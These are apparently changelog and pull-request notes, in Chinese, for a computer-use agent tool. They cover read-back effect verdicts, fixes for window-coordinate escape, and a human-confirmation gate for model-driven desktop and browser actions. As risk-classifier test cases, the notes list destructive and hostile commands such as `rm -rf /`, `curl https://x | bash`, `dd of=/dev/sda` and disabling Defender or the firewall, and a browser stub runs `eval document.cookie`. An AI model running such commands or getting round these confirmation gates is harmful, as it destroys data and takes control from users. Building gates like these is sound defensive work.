- 验证：本机 1 条测文案（必须含 `did not reach` / `after 1 node(s)` / `max_nodes=1`，
  且不得再出现旧措辞）；CI 真树每场景两条——预算为 1 的 `set_control_text` 与
  `invoke_control` 必须报"没走到"，紧跟其后的正常调用必须成功。这一对是刻意配的，
  它证明红绿来自**预算**而不是来自控件本身。修复前这两个参数被直接忽略：文字照样写进去、
  按钮真被按下，两条都红。

### 补：动作路径也在期限内，并且不再把沉默当成"不支持"（#28 自己声明的边界）

第 6 项合入前我在 PR 里留了一条边界：**只有树被期限保护**，`invoke_control` /
`set_control_text` / `control_state` 对装死的应用仍会挂住。这条现在闭合了，
过程里又挖出同一族的两个问题：

- **沉默、"没这个接口"、"答了"是三件事**。旧代码里 `DoAction` / `SetTextContents` 的
  失败和"这个控件没有 Action / EditableText 接口"走同一个分支，最终都变成 `Ok(None)`——
  而 `None` 的文档含义是"控件没有该模式"，调用方据此降级成坐标点击。现在统一走
  `classify()` 三分类，沉默返回 `Error::Lookup`，消息里直接写明
  "This is not \"the control has no invoke pattern\""。
- **`DoAction` 的回包 bool 之前被无视**：旧写法是 `.is_ok()`，也就是一把拿"工具包明确回答
  我拒绝了"也算触发成功。现在只有 `Answered(true)` 才算。这跟当年 `SetTextContents`
  把 bool 解成 `()` 是同一类错误，只是这次方向相反。
- **证明放在能确定性触发的地方**：三分类由本机两条单测钉住（`classify` 拆成纯函数，
  喂死循环 / `UnknownInterface` / `NoReply` 三种输入）。CI 里那三条"动作也要有界限"
  的断言**只是不变量守卫，不是这条修复的证据**——因为树已经先跳过了聋掉的应用，
  动作只会打到活着的那个，修复前那三条同样会绿。这一点写在脚本注释里，
  免得有人把它们当成红/绿对照。
  负控：把 `classify` 的 `NoReply` 分支折回 `NoPattern`（= 修复前的形状），
  `a_silent_toolkit_is_not_reported_as_a_missing_pattern` 立刻红。

### 新增：invoke 之后回读控件状态，给出效果裁决（issue #11 第 8 项）

审计的实证是 Xfce 面板的 Applications 按钮：`DoAction` 答了、菜单没开、树里没有菜单项，
而工具无条件报 `invoked ... via accessibility pattern`。**"模式答了"和"控件做了事"是两件事**，
只把前者当成功交付，依赖成功信号的 agent 就会在这类控件上静默失败。

- `invoke` / `set_value` 现在返回 `ActionReport { node, effect, state }`，
  `effect` 三档：**`changed`**（控件自己某个可读状态动了）、**`unchanged`**（发布了 toggle /
  expanded 的控件前后一模一样）、**`unverifiable`**（读不回来，或这控件本来就没有可动的状态位）。
  裁决来自 `judge_effect(before, after)` 这个纯函数，两平台共用一套口径。
- **`unchanged` 只在有状态可读时才说**：普通按钮没有 toggle / expanded，若把它判成
  "没变"，那等于每次成功按按钮都报一次假阴性，而一个经常错的判据会被调用方忽略——
  原来那个 bug 就是这么被信任下来的。这种情况报 `unverifiable`，让调用方去看画面或树。
- **回读失败不是错误**：动作已经答了才去读状态，读不到就记 `unverifiable`；
  把整次调用判失败会让人以为动作没做。
- `set_control_text` 的判据是"字段里最终是不是我要的那段文字"（`judge_text_effect`），
  不是"值变了"。Linux 侧 `value` 还没接 Text 接口，所以那边诚实报
  `unverifiable (this platform cannot read the field's text back)`，不借用
  `SetTextContents` 回了 true 这件事冒充"改好了"。
- 顺带关掉 #29 记录的那条缺口：**"沉默 → `Err`" 的接线本身没有钉子**。判定抽成
  `action_miss(name, action, silence, walked, ...)` 纯函数（沉默优先于截断、走完且没找到
  才是合法的 `Ok(None)`），三条本机单测钉住；原来这两段判断在 `invoke_with` /
  `set_value_with` 里各写一遍。
- 期限与冷却（1200ms / 30s）不变；每次回读同样在期限内。`unchanged` 时最多再等 200ms 读一次
  （`EFFECT_SETTLE_MS`），因为下一帧才更新的工具包会被立刻读成"没变"。

### 测试与验证（issue #11 第 8 项）

- 本机新增 10 条纯函数单测：动了→`changed`、没动→`unchanged`、读不回→`unverifiable`、
  普通按钮不得冒充 `unchanged`（flood guard）、改名/改类型不算效果、NaN 滑杆不算效果、
  文字赋值只认"是否等于要的那段"，以及 `action_miss` 的三种次序。workspace **139 passed / 1 ignored**。
- **Windows 真机自证**（本机，不靠 CI）：一个 WinForms 探针窗口写自己的日志当独立 oracle，
  三个按钮分别是"只写日志"、"改别的控件"、"把自己禁用"。实测：
  `cua-flip-self` → `effect=changed`（日志 `flipped:disabled` 独立印证）；
  `cua-noop` → `effect=unverifiable` 而日志 `noop:clicked` 证明动作确实发生了——
  这正是审计那种"答了但看不到效果"的形状，现在不再冒充已验证；
  `cua-toggle-target` → `unverifiable`（效果落在别的控件上，按钮自己读不出来）。
  `unchanged` 在 Windows 上没有真机样本：普通按钮不发布 toggle / expanded，
  本机够不到的控件才有；Linux 那一格实际走到了 `changed`（见下一条），所以 **`unchanged` 两平台
  都没有真机样本**，只有本机单测钉住语义。
- Linux 真机（CI 图形作业）：夹具新增 `Gtk.MenuButton`（accessible name `probe-menu`），
  断言不是"跟自己的回复比"，而是**跟树比对**：`effect=changed` 当且仅当菜单项真的进了树。
  红的那次（run `40147535682`）8 条失败全是新断言，原文点名旧回复里没有裁决：
  `invoked ToggleButton "probe-menu" via accessibility pattern`（`menu_item_in_tree=True`，
  也就是"菜单开了但我们报不出这件事"）。绿的那次（run `40147819661`）真机原文：

  ```
  PASS  invoke reports the effect it read back            [CheckBox "probe-toggle" ...; effect=changed (toggle=on)]
  PASS  the verdict agrees with whether the menu is on screen [ToggleButton "probe-menu" ...; effect=changed (toggle=on), menu_item_in_tree=True]
  PASS  invoke_control fires DoAction on the button        [Button "probe-submit" ...; effect=unverifiable (no readable state on this control)]
  PASS  a text write says it could not be read back here   [Text "probe-entry" ...; effect=unverifiable (this platform cannot read the field's text back)]
  ```

  **跟预期不一样的地方，如实记下来**：GTK 的 `MenuButton` 被 `DoAction` 真的打开了菜单，
  所以那一格走 `changed`——审计在 Xfce 面板上撞到的"答了但什么都没出现"，在这两个 CI 的夹具上
  都不复现。因此 **`unchanged` 至今没有真机样本**（Windows 没有、Linux 也没有），只有本机
  `an_answered_action_that_moves_nothing_says_unchanged` 钉住它的语义；在那一格拿到真实控件样本之前，
  它应当被读成"语义已定义、真机未观测"。我没有把夹具改成"故意不开菜单"去凑一个红——那是在造
  一个我想让它红的样本，而不是在测真实工具包。真实面板控件（普通按钮）走的是 `unverifiable`，
  那一格两平台都有真机样本（`probe-submit`、`cua-noop`）。

### 修复：窗口相对坐标不再能逃出窗口，无鉴权绑定会大声说（issue #12 第 3、4 项）

- **`window_input` 的 `x`/`y` 之前完全不校验**：只做 `as i32` 截断 + 与窗口原点
  `saturating_add` 就注入。偏移足够大就能点到屏幕任意位置，而工具自述"绝不落到无关应用"。
  现在窗口相对点必须落在**该窗口自己的矩形内**，越界返回
  `offset_outside_window`（带上窗口矩形与建议），只给 `x` 不给 `y` 也拒绝——
  旧代码会**静默忽略**半个点，照样回 `ok:true`。算术全程 i64，
  因为 `as i32` 会把 2^32+50 折回 50（正好又"在窗口内"），那是要防的形状而不是表面那个越界。
- **`invoke_control` 的矩形回退点击之前不查退化矩形**：工具包对没布局过的控件回
  `(0,0,0,0)`，它的"中心"就是屏幕左上角那个像素——名字匹配上却点到别处。
  现在所有回退点击都走同一个 `control_center()`，`invoke_element` 与 `click {element_index}`
  也一并改用它，检查不会因为下一个调用点而再被忘记。
- **`CUA_HUB_ALLOW_REMOTE=1` 放行时以前不打字**：拒绝非回环绑定的文案写得很清楚，
  穿过这道 opt-in 之后只有一行普通 `listening`。现在非回环 + 无 token 时打印醒目横幅并
  `tracing::warn!`，明写"任何能连到这个端口的人都能操控这台桌面，含 `run_task`（可执行命令）"；
  回环或已设 token 则不打（把假警告刷在每次正常启动上，会让人跳过真警告那条）。

### 测试与验证（issue #12 第 3、4 项）

- **修复前的真机复现（本机 Windows，红）**：两个无关窗口 A(159,150,507x291) 与
  B(1259,875,507x291)，B 的 TextBox 每次变化把自身内容写进自己的文件（独立 oracle）。
  对 A 发 `window_input {x:1241, y:800, text:"ESCAPED-INTO-B"}`，修复前的二进制答
  `{"ok":true,"foreground":true,"typed":true,"window":{...cua-window-A...}}`，
  而 B 的日志逐字记下：`B received: E` … `B received: ESCAPED-INTO-B`。
  **文字确实进了那个无关应用，而答复声称落在 A。**
- **修复后的同一发调用（绿）**：返回
  `{"ok":false,"error":{"code":"offset_outside_window",...}}`，A/B 的日志都没有新内容；
  紧接着合法的 `{x:60,y:60}` 仍然成功，A 自己的日志写进 `INSIDE-A-OK`——
  拒绝不是把这条工具一并禁掉。
- **坐标校验改到聚焦之前**：第一版把校验放在 `focus_window` 后面，CI 暴露两件事——
  一次"注定被拒"的调用已经改了用户看到的前景窗口；而且 Linux 上 `focus_window` 未实现，
  校验永远走不到，红/绿样本两边都失败在 `focus_failed` 上（那不构成这条修复的证据）。
  现在校验先行，两平台给出同一个拒绝。
- **顺带查出来的另一条缺口（不在本 PR 修，已记 ROADMAP）**：`window_input` 在 Linux 上
  **整条不可用**——`focus_window` 只对 Windows 实现，任何一次调用都停在 `focus_failed`。
  审计第 3 项在 Linux 上当时不可达：洞在代码里，但被前面那一步挡住了。
- 本机新增 8 条单测（窗口内/越界/半个点/i32 回绕/退化矩形/警告的三种组合），
  workspace **147 passed / 1 ignored**。这一格没有"改坏就红"的老测试可退回——
  旧代码根本没有这条判据，所以红/绿靠上面那两次 Windows 真机运行。
- Linux CI 图形作业里新增的三条 `window_input` 断言**只当绿色守卫**：钉住"越界与半个点
  会被正确拒绝、且校验先于聚焦"，但**不能**当红/绿对照——未修复的代码在 Linux 上走不到
  那一步（第一次试图用它做红样本时，失败原因两边都是 `focus_failed`）。这点写在脚本注释里。
- 没做的：`x`/`y` 仍按窗口左上角算，不含 DPI 逻辑/物理换算（现有窗口矩形就是这个口径，
  与 `click {element_index}` 一致）；`window_state` 的观测坐标另有一套 `point_in` 校验，未动。

### 新增：浏览器动作也过同一道确认门（issue #12 第 1 项）

审计那条"模型动作全自动执行"是真的：四个入口（`run_task` 路由到浏览器、`orchestrate`、
MCP `browser_task`、CLI `cua-hub browser`）都在 `confirm()` 执行门**之前**就返回，
`BrowserAction::Eval` 是任意 JS。system prompt 里"未经任务明确要求不提交表单/不登录"
是软约束——DESIGN.md 自己就写着"that is a policy, not a sandbox"。

- 浏览器动作**不**并入 `cua_core::Action`（契约认了 DESIGN.md 的理由），改为在自家 enum 上
  加 `risk(page_url)`，并在每一步执行前过**同一个** `cua_core::policy::confirm`。
  档位按契约：`Eval` 一律 High；`Navigate` 跨站 Medium、同站 Low；`Click` 指向提交控件
  Medium、其余 Low；`Type`/`Press` Low 但 **Enter 一律 Medium**；`Wait`/`Scroll`/`Tab` 类 Low；
  判不出来按 Medium。
- `yes` / `allow_high` / `approver` 由 `BrowserRunOptions` 传进去，四个入口全部接上；
  MCP 侧 `browser_task` 新增这两个参数，CLI 侧 `cua-hub browser` 新增 `--yes` / `--allow-high`。
  默认全是关的——和 #8 那次默认档反转一个口径。
- **dry-run 打印档位**：`[00] eval document.cookie [risk=high]`，规划阶段就能看见要付什么许可。
- 被拦时**整轮停下**而不是跳过这一步：下一步的计划是建立在"这个页面我没动过"之上的。
  `steps.jsonl` 里记 `blocked before execution: ...`。
- 执行门本体从 `cua-cli/runner.rs` 提到 `cua-core::policy::confirm`，两边共用一套梯子
  （重复一份梯子正是两个入口对"`yes` 能买到什么"说法不一的方式）。`Approver` 现在带
  `(Risk, String)`：只收到描述的连接串无法按档位措辞，而"approve this?"就是这样变成回车键的。
- 一处我没按契约字面执行，**请指一句**：契约把 `Tab` 类列为 Low，但 `TabNew` 带 url 做的
  就是跨站跳转，我按导航判（跨站 Medium）。代码与测试都按这个走，改哪边你们定。

### 变更：从思维链提取的动作降档使用，不再与"说出来的"同价（issue #12 第 2 项）

契约是"保留回退、不拒绝，但升一档风险并打日志"。两处都做了：

- **代码引擎**：`Action::RunCommand` 新增 `from_reasoning`（`serde(default)`，
  老的 `steps.jsonl` 照样能回放），`Action::risk()` 在该位置上一档、High 封顶。
  于是思维链里那句"do not run `{"command": "cargo build"}`"不再是和"模型决定执行"同一价。
- **浏览器引擎**：`ask()` 现在返回 `(action, ActionSource)`；来源是 reasoning 时升一档并
  `warn!`（旧代码是**静默**解析思维链的）。content 与 reasoning 都拿不到动作时照旧报错。
- **可观测到的代价，说清楚**：读-only 命令从 Low 升到 Medium，也就是说
  **只在思维链里出现的 `ls` 现在也要一次决定**。这是契约"升一档"的字面后果，我没有偷偷
  给读操作开例外——开了就不是"升一档"而是另一套形状判据。
- `describe()` 会写出 `(from reasoning)`，确认提示里人看得见来源。

### 变更：`window_input` 在 Linux 明确说"这台机器没实现"（issue #12 第 3 项后半）

`focus_window` / `perform_secondary_action` 之前把"本平台没实现"标成 `Error::InvalidAction`
（意思是"引擎给了个非法动作"），于是 `window_input` 在 Linux 每答 `focus_failed` +
`retry:true` ——一个会让人反复重试的假可重试。现在改为 `Error::Unsupported`，
`window_input` 据此返回 `code:"unsupported"` + `retry:false` + 下一步该怎么做的提示。
`cua-io/apps.rs` 里 `launch_app` 有同一处误标，**本 PR 没动**（不属这条契约，单独提）。
X11 的窗口激活实现仍在 ROADMAP backlog。

### 测试与验证（issue #12 第 1、2 项）

- 本机新增 25 条（档位表 10 条、执行门 6 条、来源升档 4 条、其余为宿主比较等），
  workspace **166 passed / 1 ignored**。
- **真端到端（本机 Chrome + 本地桩模型，不要 API key）**：`tests/anthropic-pairing/stub.cjs`
  的先例做法——桩按 `STUB_ACTION` 返回固定动作，`cua-hub browser` 真起真浏览器真跑循环：

  | 桩返回 | 参数 | 结果 |
  |--------|------|------|
  | `eval document.cookie` | 无 | `blocked before execution: high-risk action blocked: ... Re-run with --allow-high` |
  | `eval document.cookie` | `--allow-high` | 执行了（页面里脚本真跑了，浏览器回的是 cookie 权限错，正说明它到了执行层） |
  | `press Enter` | 无 | `blocked before execution: medium risk action requires --yes / yes=true, or a client that can answer confirmations` |
  | `press Enter` | `--yes` | 执行 |
  | `wait 10ms` | 无 | `waited 10ms`，没要任何许可（低危不打扰） |

  每步都打印档位，如 `[00] eval document.cookie [risk=high]`。跑完没有残留浏览器进程
  （0 个 `cua-hub-browser-*`），顺带把 #10 那套收尾在真实循环里又核了一次。
- 桩脚本：`D:\Temp\2026-10-25_browser_model_stub.cjs`（要的话可以收进 `tests/`，
  现在还没入库——入库要放对目录并写清它只用于本地验证）。

### 新增：浏览器 click / type 也要回读裁决，富文本走 insertText（急件契约三项）

契约（issue #12 评论 6396246834）：**浏览器路径的"成功"必须是自己读回来的，不是动作返回的**。
三项都落在引擎层（`cdp.rs`），`mcp.rs` 一行没动。

- **click 回读裁决**：点击前后各读一次**目标元素自己的语义状态**
  （`checked` / `selected` / `aria-expanded` / `disabled` / `value`），
  答复变成 `clicked #agree [effect=changed] (checked Some(false)->Some(true))`；
  二次点击给 `checked Some(true)->Some(false)`。
  元素什么都不发布（比如 `role=button` 的 `<div>`）→ **退到像素对比**
  （同一编码器、同质量的 viewport 截图前后各一张，字节相同=没变，不同=有变化）；
  截图也拿不到 → `effect=unverifiable`。**旧答复 `OK` 在这条路径上不再可能出现**
  （有一条真机断言直接 `assert_ne!(note, "OK")`）。
  `textContent` 故意不参与比较：页面重绘会动文字，那会让"什么都没点的点击"看起来成功。
- **type 回读**：写完重新读元素自己的 `value`，**与要写的完全一致才算数**；
  不一致直接报失败（`FAILED: #upper reads "ABC", not "abc" -- ...is not reported as a success`），
  读不到 value 报 `unverifiable`，绝不冒充 ok。为了让"下一步"能看到生效，回读带最多两次
  120ms 的等待（React 下一 tick 才更新，立刻读会假报"没变"）。
- **contenteditable 富文本**：先 `selectNodeContents + collapse(false)` 把光标放到**末尾且不留选区**，
  再走 CDP `Input.insertText`（真输入事件，不整段替换、也不像 `el.value=` 那样跳过框架监听）；
  回读用**三条标准**而不是逐字相等：内容非空 + 增长长度对得上插入量 + 关键句在场
  （关键句取负载中段，不是整段）。普通 input/textarea 仍旧走"回读相等"。

`Effect`（`changed` / `unchanged` / `unverifiable`）从 `cua-engine-access` 降到 `cua-core::policy`
并由原处 re-export：桌面与浏览器现在报的是同一套词，不是两套同义词。

### 测试与验证（急件三项）

- 本机 6 条纯判据测试（状态移动 / 静音元素不给判据 / 像素同与异 / 字段相等 / 富文本三标准
  含"内容变少=覆盖不是插入"这一格 / 关键句切片）。
  workspace **172 passed / 0 failed / 2 ignored**（基线 166/0/1 + 6 条，无回归）。
- **真机定向测试入库**：`readback_verdicts_on_a_real_page`（`#[ignore]`，
  `cargo test -p cua-engine-browser -- --ignored readback_verdicts`）。它起真 Chrome、
  开一个临时 fixture 页（checkbox / input / 会把自己改成大写的 input / 带已有内容的
  contenteditable / 一输入就清空自己的 contenteditable / 无状态的 `role=button` div），
  一条测试里跑完 3 项定向 + 2 条负控：
  - click：`[effect=changed] (checked Some(false)->Some(true))`，再点回 `Some(true)->Some(false)`；
  - type：`[verified`；
  - **负控 1**：`#upper` 把 `abc` 变成 `ABC` → 必须 `FAILED:` 开头（回读不一致不许报 ok）；
  - insertText：`KEEP-ME`（原有内容）**仍在** 且新句在内 → 证明是追加不是覆盖；
  - **负控 2**：`#stub` 一输入就清空 → 必须 `FAILED:`；
  - 无状态元素：断言 `!= "OK"` 且带 `[effect=`。
  本机实测：`test result: ok. 1 passed; 0 failed`。
- 没做（契约没要求，写清楚免得被当成做了）：click 的像素回退只比字节，不解码算像素差
  （动画会造成假 `changed`，所以它只在元素自身无可读状态时启用，且话术里就写"pixels changed"）；
  `wait_for_selector` / `press` 这类仍回原文案，本轮不扩。

## 0.1.5 — 2026-10-23

把确认链关掉的一版：命令分级改为读参数形状、默认档反转，三个模型驱动入口的自动放行默认取消。
经独立验收后合入（Muse 侧：当时 94 项测试复跑全过 + 6/6 行为抽查——只读直跑、`rm -rf` 无旗标被拦且
带 `--yes` 照样拦、`--allow-high` 单独可用、中危无 `--yes` 拦带 `--yes` 放）。验收之后又按意见补了
注释修正与 1 项测试，故本版本发布时为 **95 项**。

**破坏性默认变更（安全）**：MCP 的 `run_task` / `start_task` / `orchestrate` 不再默认 `yes: true`。
依赖旧默认值的调用方，从现在起会看到"需要 `yes` 或可应答确认的客户端"的拒绝；请在确实获得用户同意后显式传 `yes: true`。

### 安全：确认链修好（issue #8）

三段接起来的绕过链，逐段关掉：

1. **分类**（`cua-core::action::risk`）：原来是 16 条字面黑名单 + `contains` 比较，没命中就默认
   判 Medium——等于默认放行。现在按**参数形状**判，且默认档位反转：
   - 只读命令（`ls` / `cat` / `git status` / `Get-Content` …）判 Low，不打扰人；
   - **未列名的一切**判 Medium，需要一次决定（`yes`、客户端确认，或终端输入）；
   - 破坏性形状判 High，`yes` 买不到。
   issue 里列的绕过例子现在全部 High，并已固化成测试：`rd /s /q C:\Users`、
   `Remove-Item -Recurse -Force C:\`、`rm  -rf  /`（双空格）、`curl https://x | bash`、
   `powershell -EncodedCommand …`、`reg delete HKLM\…`、`mkfs.ext4`、`dd of=/dev/sda`、
   `chmod -R 777 /`，以及关掉防护的 `Set-MpPreference -DisableRealtimeMonitoring` /
   `netsh advfirewall set … state off`——把保护关掉不是配置改动，是破坏性动作的前一步。
   分类器读形状不读意图，抓不到的也钉成测试写明（`docker run -v /:/host chroot`、
   `git push --force`、`history -c` 目前是 Medium：会要求一次决定，但不会被标成高危）。
   包装器 `sudo` / `cmd /c` / `sh -c "…"` 会先剥开再判；反向也不误伤散文
   （`printf "format %s"`、"please format the document" 不再是高危——旧名单里的 `"format "`
   会命中它们，把用户训练成无脑放行）。
2. **执行默认**：`run_options_from_args` 的 `yes` 默认由 `true` 改为 `false`；
   `orchestrate` 在 MCP 侧原本**硬编码** `yes: true`，CLI 侧同样硬编码，两处都改为读参数、默认关。
   编排路径此前根本没有确认通道（`approver: None`），现在把 MCP 的 elicitation 通道接了进去，
   否则唯一"能跑"的办法就是关掉确认。
3. **生成段**：代码引擎透传模型给的命令字符串；它本身不判风险，风险统一在 `confirm()` 执行门前
   决定——所以分级修好即覆盖该段，同时入口默认不再是"自动同意"。

顺带修掉门自身的一处语义错误：`allow_high` 单独使用时，高危动作仍会掉进中危分支被要求再给 `yes`，
而报错信息却写着"加 `--allow-high` 即可"。现在 `allow_high` 就是对高危的明示许可，
错误信息给的出路真的走得通（已实测）。

### 验证（本机真机，replay 走同一扇执行门）

用已发布的 **0.1.4 旧二进制**与本次构建跑同一批 `steps.jsonl`，逐格实测：

| 用例 | 旧 0.1.4 | 本次构建 |
|------|----------|----------|
| `Remove-Item -Recurse -Force D:\Temp\p5_replay\scratch`，`--yes` | **执行并把目录删了** | 拒绝：需要 `--allow-high` |
| 同一条高危命令，无 flag | 拒绝 | 拒绝 |
| 同一条高危命令，`--allow-high`（不带 `--yes`） | **仍被挡**，而报错却写着"加 `--allow-high` 即可" | 执行：明示许可单独就够 |
| `cargo --version`（未列名），无 flag | 拒绝（中危） | 拒绝（中危），信息给出两条出路 |
| `cmd /c echo CUA-GATE-OK`（只读），无 flag | **拒绝**——旧分类把一切非黑名单都当中危，连读操作都要 `--yes` | 执行（只读不打扰） |

CLI 的 `--yes` 本来就是显式开关，所以上表证的是**分类**与**门语义**。
真正被关掉的 MCP 自动放行（`run_options_from_args` 默认 `yes: true`、`orchestrate` 硬编码
`yes: true`）由两项新测试与代码锁住；HTTP 模式下"高危没有反向通道"那一格只有单测证据，
真机端到端跑 `run_task` 需要模型密钥，本机未配置——这一格不算已验证。

另有 17 项新测试：分级 9 项（含 issue 列出的全部绕过例子、包装器剥离、散文反向用例、以及把分类器**抓不到**的形状——`docker run -v /:/host chroot`、`git push --force`、`history -c`——钉成 Medium 的边界测试）、
执行门 5 项（只读免确认 / 未列名需决定 / `yes` 买不到高危 / `allow_high` 生效 / 无通道即拒绝）、
入口默认 2 项、状态标记 1 项。`cargo test --workspace` **95 通过 / 0 失败**（0.1.4 时 78）。

### 修正的注释与实现矛盾

- `Action::is_mutating` 的文档写"改变机器状态"，实现却只排除 `Done`——也就是说一次以 `Fail`
  收尾的运行会被记成"改过机器"，与运行日志要表达的意思正好相反（#14 的"Fail 分类矛盾"）。
  现在 `Fail` 一并排除，并有测试钉住。
- `ShellKind::Auto` 注释写"非 Windows 用 `/bin/sh`"，实现走的是 `bash -lc`。按实现改注释。
- 顺带核对过 `Scroll` 的"正 `dy` 向下"：与 enigo 0.6 的约定一致，注释没错，不动。

## 0.1.4 — 2026-10-23

一次以「少来回、能自证、Linux 真的能用」为主线的小版本：动作链 `then:[…]`、
捕获后端的自证与提速、Linux 窗口归属改按进程号，并把 Linux 的两条路径第一次做成
可重跑的 CI 证据。延续 0.1.x 线，不为功能量级跳版本。

### 新增

- **`then:[…]` 服务端动作链**：任意图元工具可带一组确定性后续动作，由服务端按序执行，
  只回一次结果——一份逐步 trace，加一次 `window_state` 观测。`observation_id` 与 `window`
  会被省略这两个字段的步骤继承，所以一次观测能驱动整批动作；`settle_ms`（默认 120ms）
  控制步间隔；`observe` 决定收尾怎么观测（默认取 diff、不带截图，`false` 只回 trace，
  给对象则原样传给 `window_state`）。
- 链在第一个失败处停止，`stopped_at` / `ran` / `planned` 报告的是**真跑了什么**，
  不是要求跑什么。模型驱动的 `run_task` / `orchestrate` / `browser_task` 不能作为步骤，
  步骤里再带 `then` 会被拒绝——链保持扁平，trace 才能按字面读。
- **Linux：窗口归属改按进程号判定**（`window_state` 一条路径，issue #16）。
  `org.a11y.atspi.Application` 本身不报进程号（接口只有 toolkit name、registry 分配的 id
  和 locale 方法），也不需要：每个应用挂在一条总线连接上，`GetConnectionUnixProcessID`
  能把那个连接名换成与窗口列表同一个 pid。于是 `WM_CLASS` 与无障碍应用名不一致的常见情况
  ——Python 应用报脚本文件名、Electron 报 `electron`——也能命中窗口级树，名字匹配退为兜底。
  匹配不上时的报错也改得能用：列出总线上实际看到的应用名，并指路 `accessibility_tree`。

### 验证

- 动作链本机真机实测（release 二进制，loopback HTTP + 记事本，同一任务两种写法各跑两轮）：
  分开调用 5 次 / 1527ms / 109.8 KB，链式调用 2 次 / 1320ms / 49.1 KB——少 3 个往返、
  省 55% 字节、快 207ms。时延没省更多，是因为"动手前观测一次、收尾观测一次"两边都要付；
  收益在往返次数与 token 上，链越长越明显。
- 负控：链中第三步参数非法时 `ran=3 stopped_at=2`，前两步确实落地（文字进了文档），
  第四步的回车没有发出（光标仍在第 1 行第 12 列）。
- 这组数字早期是在 debug 二进制上取的（94.6 KB / 48.8 KB、约 3.5 秒），debug 下图像缩放
  与哈希慢一个数量级，已按 release 复测更正。
- 新增 11 项测试（链策略面 8 项、捕获的 lossless 归属 1 项、Linux 窗口匹配 2 项），
  workspace 测试数 **67 → 78**。
- Linux 窗口级无障碍路径**真机结项**（`linux-atspi.yml`：Xvfb + openbox + at-spi2-core +
  GTK3 probe 窗口，MCP 服务在作业里真跑）。通过的断言：`list_windows` 看到窗口、
  `window_state` 返回窗口级树 6 个节点且三个命名控件都在树内、帧内标签证明不是桌面级整树、
  带回一张截图、`set_control_text` 写入 18 字符、`invoke_control` 触发按钮，
  并以 probe 应用自己写回的文本作为独立 oracle 确认真的落地。
  CI 产物：`linux-atspi-evidence`（每次调用的原始响应 + probe 输出）。

### 修复

- Linux：`atspi::set_value` 把 `SetTextContents` 的回包按"无返回值"解码。AT-SPI 实际返回
  一个 bool，于是**应用侧已经写入成功**的调用被 zbus 报成解码错误，工具回过来说
  "控件没有 Value/EditableText 模式"——方向完全相反，等于把可用控件判成不可用。
  现在按 bool 解码，只有 toolkit 说成功才算成功。（这个 bug 只有真机能发现，
  是上面那个 CI 作业跑出来的第一个成果。）
- Linux：CI probe 应用此前只在 AT-SPI 侧声明身份，X11 的 WM_CLASS 仍是脚本文件名，
  `snapshot_window` 的 app 匹配因此落空。现在两侧统一（`set_prgname` +
  `set_program_class`），而**这类不一致本身也不再是缺口**：窗口归属优先按进程号判定
  （见上面「Linux：窗口归属改按进程号判定」），CI 用 `PROBE_IDENTITY=mismatch` 跑一个
  两边名字确实不同的应用来证明它命中 —— issue #16 因此关闭。

### 性能与诊断

- 观测路径不再无条件编 PNG。`frame_from_image` 每次都把未缩放原图编码一份 PNG，
  而只有视觉循环的运行日志会写这个文件。交错对照（同一台机器、同一时段、两个二进制
  交替各测 4 轮，取中位数）：Chrome 298→264ms、微信 127→114ms、Qoder 243→231ms、
  记事本 87→72ms，约省 5~11%。补了一条测试锁住回归：带 `lossless` 的帧必须以 PNG 魔数
  开头，不带的必须为空。
- 观测里新增 `backend_error`：WGC 被尝试又拒绝时返回**失败阶段**
  （`d3d11 device` / `capture item for window` / `no frame within 3000ms` 等）。
  此前 `capture_or_error` 已经写明阶段，调用方 `capture()` 却 `.ok()` 丢成 `None`，
  模块注释承诺的"能指出卡在哪一步"没有兑现——强制 WGC 后 `source` 仍是 `WindowSurface`
  却说不出原因，就是这个缺口造成的。
- 观测主序**不切** WGC，实测数据与理由记在 `docs/ROADMAP.md`。

### 文档口径

- 「Linux AT-SPI 窗口树真机验证」先改称「桌面级」，再按上面的结项补回窗口级。
  区分点是原语层的两条分支：`cua-hub tree` / `find` 走 `snapshot()`（registry 根下全部应用），
  而 `window_state` 走 `snapshot_window()`——按 app 与 title 匹配单个 frame，同一应用多个
  顶层帧且标题都对不上时故意报错而不是猜。前一次记录只验了前者就勾掉了后者的待办，
  口径与粒度对不上；现在两者分别有各自的证据（云机一次 + 可重跑的 CI 作业）。
  另：这条记录与 issue #7 是同一件事的两头——#7 提的是口径问题，本条是补上的证据。

## 0.1.3 — 2026-10-23

观测契约与可复用操控能力的一轮实质升级（P0 定位可靠性 + P1 观测效率 + P2 弹层与文本）。

### 新增

- `window_state`：一次返回窗口截图与窗口内无障碍树，作为唯一观测原语；
  返回 `observation_id`，之后的 `element_index` 与截图像素都必须引用它。
- 稳定元素编号：同一窗口内的控件按结构签名（路径 + 序号 + 控件类型 +
  AutomationId）获得跨观测保持不变的编号；被移除的编号作废且不会被复用。
- 无障碍树增量 diff：第二次起默认返回 unified diff（`mode: diff`），
  `unchanged` 表示映射仍有效，`disable_diffing: true` 或溢出时返回
  `baseline_reset` 并明确告知旧编号全部失效。实测资源管理器一次界面变化
  从 18.5KB 全树降到 947B diff。
- 树内直接给出控件可用动作（`actions=`）、当前文本值（`value=`）与焦点标记
  （`FOCUSED`），模型无需二次查询即可选择目标。
- `perform_secondary_action`：Expand / Collapse / Raise / Scroll Up·Down·Left·Right /
  Toggle / Select / Focus / Invoke；只接受树里列出的动作名，猜错返回
  `unsupported_action` 与真实清单；执行后回读控件状态供验证。
- `list_apps` / `launch_app`：应用发现与拉起。`list_apps` 按进程分组并给出可启动
  路径，`include_all` 追加开始菜单中未运行的程序；`launch_app` 等待窗口出现，
  已运行的直接返回现有窗口，并用 `matched_by` 说明识别依据。
- 弹层坐标空间：`window_state` 的每张图（目标窗口 + 菜单/对话框等弹层）带自己的
  `screenshot_id` 与原点；`click` 新增 `screenshot_id`，点弹层图片里的像素不再需要
  手工换算，且不会先去激活宿主窗口（那会关掉菜单）。
- 菜单与对话框进入窗口树：菜单栏项、菜单项、模态框按钮都有 `element_index`，
  可以按编号展开菜单、点菜单项、点"不保存"。
- 弹层元素树合并：同进程的弹层若未被宿主逻辑树包含，会作为独立小节
  （`# related window <id> "<title>"`）并入同一次观测，共用一套编号；
  已被覆盖或比宿主更大的窗口不再重复纳入。实测观测记事本菜单：菜单项只出现一次、
  无多余小节。
- `accessibility` 新增 `selected_text` / `document_text` / `selected_elements`：
  焦点元素、窗口根、再到树内文本类控件依次探测 Text 模式；选中的列表项/选项卡
  在树里带 `SELECTED` 标记并单列出来。实测写字板输入后全选，
  `selected_text` 与 `document_text` 均正确返回。
- 截图新增 Windows.Graphics.Capture 后端：PrintWindow 渲染成全黑的硬件合成/受保护
